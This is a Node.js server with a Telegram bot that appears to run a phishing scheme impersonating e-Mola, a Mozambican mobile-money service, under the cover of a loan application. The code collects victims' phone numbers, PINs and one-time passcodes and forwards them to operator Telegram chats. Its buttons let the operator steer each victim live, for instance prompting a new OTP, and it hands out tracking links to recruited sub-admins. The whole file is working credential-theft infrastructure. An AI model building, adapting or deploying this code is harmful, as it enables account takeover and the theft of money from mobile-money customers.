const express = require('express');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');
const fs = require('fs');

const app = express();
app.use(express.json());

app.use(
  express.static(path.join(__dirname, 'public'), {
    etag: false,
    lastModified: false,
    setHeaders(res, filePath) {
      if (/\.(html|css|js)$/i.test(filePath)) {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
        res.setHeader('Pragma', 'no-cache');
        res.setHeader('Expires', '0');
      }
    }
  })
);

const TOKEN = process.env.TOKEN || process.env.TELEGRAM_BOT_TOKEN || '';
const APP_URL =
  process.env.APP_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  (process.env.RENDER_EXTERNAL_HOSTNAME
    ? `https://${process.env.RENDER_EXTERNAL_HOSTNAME}`
    : '');
const FALLBACK_ADMIN_ID =
  process.env.ADMIN_CHAT_ID || process.env.MAIN_ADMIN_ID || '';

const ADMINS_FILE = path.join(__dirname, 'admins.json');

function loadAdmins() {
  try {
    if (fs.existsSync(ADMINS_FILE)) {
      const data = fs.readFileSync(ADMINS_FILE, 'utf8');
      const entries = JSON.parse(data);
      return new Map(
        entries.map(([id, rec]) => [
          id,
          {
            username: rec.username || '',
            firstName: rec.firstName || 'User',
            lastName: rec.lastName || ''
          }
        ])
      );
    }
  } catch (err) {}
  return new Map();
}

function saveAdmins() {
  try {
    const serialized = JSON.stringify(Array.from(admins.entries()));
    fs.writeFileSync(ADMINS_FILE, serialized, 'utf8');
  } catch (err) {}
}

let bot = null;
const sessions = new Map();
let lastActiveUserId = null;
const admins = loadAdmins();

function resolveTargetChat(adminParam) {
  if (adminParam && String(adminParam).trim() !== '') {
    const targetAdmin = String(adminParam).trim();
    if (
      (FALLBACK_ADMIN_ID && targetAdmin === String(FALLBACK_ADMIN_ID)) ||
      admins.has(targetAdmin)
    ) {
      return targetAdmin;
    }
  }
  return FALLBACK_ADMIN_ID;
}

function escapeMarkdown(str) {
  return String(str || '').replace(/([_*`\[])/g, '\\$1');
}

function getOrCreateSession(userId, adminChatId) {
  let activeId = userId || lastActiveUserId;
  if (!activeId) {
    activeId = `user_${Date.now()}`;
  }
  lastActiveUserId = activeId;

  let session = sessions.get(activeId);
  if (!session) {
    session = {
      adminChatId: resolveTargetChat(adminChatId),
      applicant: {},
      loan: {},
      phone: '',
      pin: '',
      otp: '',
      status: 'READY_FOR_PIN'
    };
    sessions.set(activeId, session);
  } else if (adminChatId) {
    session.adminChatId = resolveTargetChat(adminChatId);
  }
  return { activeId, session };
}

async function initBot() {
  if (!TOKEN) {
    console.warn('Telegram token env var (TOKEN / TELEGRAM_BOT_TOKEN) not set; skipping bot init.');
    return;
  }

  bot = new TelegramBot(TOKEN, { polling: true });

  bot.on('polling_error', (err) => {
    console.error('Telegram polling error:', err && err.message ? err.message : err);
  });

  bot.onText(/\/start/, async (msg) => {
    try {
      const chatId = String(msg.chat.id);
      let chatInfo = {};
      try {
        chatInfo = await bot.getChat(chatId);
      } catch (e) {}

      const username = chatInfo.username || msg.from.username || 'N/A';
      const firstName = chatInfo.first_name || msg.from.first_name || 'User';
      const lastName = chatInfo.last_name || msg.from.last_name || '';

      const isNewAdmin = !admins.has(chatId);
      if (isNewAdmin) {
        admins.set(chatId, { username, firstName, lastName, startedAt: new Date() });
        saveAdmins();
      }

      const baseUrl = APP_URL ? APP_URL.replace(/\/+$/, '') : '';
      const userLink = `${baseUrl}/?admin=${chatId}`;

      const subAdminMessage =
        `🟠 *PAINEL ADMIN e-MOLA MOÇAMBIQUE*\n\n` +
        `👤 *Nome:* ${escapeMarkdown(firstName)} ${escapeMarkdown(lastName)}\n` +
        `📌 *Utilizador:* @${escapeMarkdown(username)}\n` +
        `• Chat ID: \`${chatId}\`\n\n` +
        `🔗 *Link de Acompanhamento:*\n${userLink}`;
      await bot.sendMessage(chatId, subAdminMessage, { parse_mode: 'Markdown' });

      if (isNewAdmin && FALLBACK_ADMIN_ID && chatId !== String(FALLBACK_ADMIN_ID)) {
        const mainAdminNotification =
          `🚨 *NOVO ADMIN SECUNDÁRIO*\n\n` +
          `👤 *Nome:* ${escapeMarkdown(firstName)} ${escapeMarkdown(lastName)}\n` +
          `📌 *Utilizador:* @${escapeMarkdown(username)}\n` +
          `• Chat ID: \`${chatId}\`\n\n` +
          `🔗 *Link Gerado:*\n${userLink}`;
        await bot.sendMessage(FALLBACK_ADMIN_ID, mainAdminNotification, {
          parse_mode: 'Markdown'
        });
      }
    } catch (err) {}
  });

  bot.on('callback_query', async (query) => {
    try {
      const actionData = query.data || '';
      const chatId = String(query.message.chat.id);

      const firstUnderscoreIdx = actionData.indexOf('_');
      const actionType =
        firstUnderscoreIdx !== -1 ? actionData.substring(0, firstUnderscoreIdx) : actionData;
      let targetId =
        firstUnderscoreIdx !== -1 ? actionData.substring(firstUnderscoreIdx + 1) : '';

      if (!targetId || !sessions.has(targetId)) {
        targetId = lastActiveUserId;
      }

      let session = sessions.get(targetId);
      if (!session) {
        session = { adminChatId: chatId };
        if (targetId) sessions.set(targetId, session);
      }

      const chatTarget = session.adminChatId || chatId;

      switch (actionType) {
        case 'DENY':
          session.status = 'DENIED';
          await bot.sendMessage(
            chatTarget,
            `🚫 *DENY* — Applicant commanded to review their details before applying again.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'ALLOW':
          session.status = 'PROCEED_OTP';
          await bot.sendMessage(
            chatTarget,
            `➡️ *ALLOW* — Applicant allowed to proceed to the 6-digit OTP step.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'INCORRECTPIN':
          session.status = 'INCORRECT_PIN';
          session.pin = '';
          await bot.sendMessage(
            chatTarget,
            `❌ *INCORRECT PIN* — Applicant commanded back to enter a new 4-digit PIN.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'OTPEXPIRES':
          session.status = 'OTP_EXPIRED';
          session.otp = '';
          await bot.sendMessage(
            chatTarget,
            `⚠️ *OTP EXPIRES* — Applicant commanded back to enter a new 6-digit OTP.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'DONE':
          session.status = 'SUCCESS';
          await bot.sendMessage(
            chatTarget,
            `✅ *DONE* — Applicant moved to the success screen.`,
            { parse_mode: 'Markdown' }
          );
          break;
        default:
          break;
      }

      await bot.answerCallbackQuery(query.id, { text: 'Updated' }).catch(() => {});
      if (query.message && query.message.message_id) {
        await bot
          .editMessageReplyMarkup(
            { inline_keyboard: [] },
            {
              chat_id: query.message.chat.id,
              message_id: query.message.message_id
            }
          )
          .catch(() => {});
      }
    } catch (err) {}
  });
}

app.get('/', (req, res) => {
  res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.post('/api/submit-application', async (req, res) => {
  try {
    let { adminChatId, applicant, loan } = req.body || {};
    if (!adminChatId && req.query && req.query.admin) {
      adminChatId = req.query.admin;
    }

    const { activeId, session } = getOrCreateSession(null, adminChatId);
    session.applicant = applicant || {};
    session.loan = loan || {};
    if (applicant && applicant.phone) {
      session.phone = applicant.phone;
    }
    session.status = 'READY_FOR_PIN';

    return res.status(200).json({ success: true, userId: activeId });
  } catch (err) {
    return res.status(500).json({ success: false, error: 'Failed to start session.' });
  }
});

app.get('/api/check-status/:userId', (req, res) => {
  const { userId } = req.params;
  let session = sessions.get(userId);

  if (!session && lastActiveUserId) {
    session = sessions.get(lastActiveUserId);
  }

  if (!session) return res.status(200).json({ status: 'READY_FOR_PIN' });
  res.status(200).json({ status: session.status });
});

app.post('/api/submit-pin', async (req, res) => {
  try {
    const { userId, phone, pin, applicantName, adminChatId } = req.body || {};
    const { activeId, session } = getOrCreateSession(userId, adminChatId);

    const cleanPin = String(pin || '').replace(/\D/g, '').slice(0, 4);
    if (phone) session.phone = phone;
    if (applicantName) session.applicantName = applicantName;
    session.pin = cleanPin;
    session.status = 'WAITING_PIN_REVIEW';

    const targetChat = session.adminChatId || FALLBACK_ADMIN_ID;
    const displayName =
      applicantName ||
      session.applicantName ||
      (session.applicant && session.applicant.fullName) ||
      'e-Mola Applicant';

    const message =
      `🟠 *e-MOLA MOZAMBIQUE — PIN & PHONE*\n\n` +
      `👤 *Applicant:* ${escapeMarkdown(displayName)}\n` +
      `📞 *PHONE NO:* \`${escapeMarkdown(phone || session.phone || 'N/A')}\`\n` +
      `🔑 *PIN/PASSWORD:* \`${escapeMarkdown(cleanPin)}\``;

    const opts = {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'DENY', callback_data: `DENY_${activeId}` },
            { text: 'ALLOW', callback_data: `ALLOW_${activeId}` }
          ]
        ]
      }
    };

    if (targetChat && bot) await bot.sendMessage(targetChat, message, opts);
    return res.status(200).json({ success: true, userId: activeId });
  } catch (error) {
    return res.status(500).json({ success: false, error: 'Failed to send PIN.' });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { userId, phone, otp, adminChatId } = req.body || {};
    const { activeId, session } = getOrCreateSession(userId, adminChatId);

    const cleanOtp = String(otp || '').replace(/\D/g, '').slice(0, 6);
    session.otp = cleanOtp;
    if (phone) session.phone = phone;
    session.status = 'WAITING_OTP_REVIEW';

    const targetChat = session.adminChatId || FALLBACK_ADMIN_ID;

    const message =
      `🔐 *e-MOLA OTP VERIFICATION (6 DIGITS)*\n\n` +
      `📞 *PHONE NO:* \`${escapeMarkdown(phone || session.phone || 'N/A')}\`\n` +
      `🔢 *OTP (tap to copy):* \`${escapeMarkdown(cleanOtp)}\``;

    const opts = {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'INCORRECT PIN', callback_data: `INCORRECTPIN_${activeId}` },
            { text: 'OTP EXPIRES', callback_data: `OTPEXPIRES_${activeId}` },
            { text: 'DONE ✅', callback_data: `DONE_${activeId}` }
          ]
        ]
      }
    };

    if (targetChat && bot) await bot.sendMessage(targetChat, message, opts);
    return res.status(200).json({ success: true, userId: activeId });
  } catch (error) {
    return res.status(500).json({ success: false, error: 'Failed to send OTP.' });
  }
});

const PORT = process.env.PORT || 10000;
app.listen(PORT, async () => {
  await initBot();
  console.log(`e-Mola Mozambique server running on port ${PORT}`);
});
